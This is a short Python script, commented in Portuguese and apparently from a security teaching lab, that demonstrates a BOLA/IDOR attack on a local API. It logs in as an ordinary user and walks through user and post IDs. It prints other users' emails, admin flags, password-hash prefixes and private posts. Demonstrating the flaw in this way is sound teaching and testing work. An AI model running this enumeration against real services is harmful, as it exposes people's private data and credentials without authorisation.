"""
Ataque 1: BOLA / IDOR (Broken Object Level Authorization)
-----------------------------------------------------------
Demonstra como um usuário comum ("bob"), autenticado legitimamente, consegue
ler os dados e os posts PRIVADOS de outros usuários apenas incrementando o
ID na URL — a API nunca verifica se o recurso pertence a quem está pedindo.

Uso:
    python attacks/01_bola_idor.py
"""
import requests

BASE_URL = "http://localhost:5000"


def login(username, password):
    r = requests.post(f"{BASE_URL}/api/login",
                       json={"username": username, "password": password})
    r.raise_for_status()
    return r.json()["token"]


def main():
    print("[*] Autenticando como usuário comum 'bob' (sem privilégio de admin)...")
    token = login("bob", "123456")
    headers = {"Authorization": f"Bearer {token}"}

    print("\n[*] Enumerando /api/users/<id> de 1 a 3 (deveria ser bloqueado para ids != bob)...")
    for user_id in range(1, 4):
        r = requests.get(f"{BASE_URL}/api/users/{user_id}", headers=headers)
        if r.ok:
            data = r.json()
            print(f"    -> user_id={user_id}: username={data.get('username')!r} "
                  f"email={data.get('email')!r} is_admin={data.get('is_admin')} "
                  f"password_hash={data.get('password_hash')[:20]}...  <-- VAZOU")
        else:
            print(f"    -> user_id={user_id}: bloqueado ({r.status_code})")

    print("\n[*] Enumerando posts privados /api/posts/<id> de 1 a 4...")
    for post_id in range(1, 5):
        r = requests.get(f"{BASE_URL}/api/posts/{post_id}", headers=headers)
        if r.ok:
            data = r.json()
            if data.get("is_private"):
                print(f"    -> post_id={post_id} (PRIVADO de owner_id={data['owner_id']}): "
                      f"{data['title']!r} -> {data['content']!r}  <-- VAZOU")
            else:
                print(f"    -> post_id={post_id} (público): {data['title']!r}")
        else:
            print(f"    -> post_id={post_id}: bloqueado ({r.status_code})")

    print("\n[!] Resultado: 'bob' conseguiu ler hash de senha, e-mail, flag de admin "
          "e posts privados de 'alice' e do 'admin', sem nenhuma autorização para isso.")


if __name__ == "__main__":
    main()
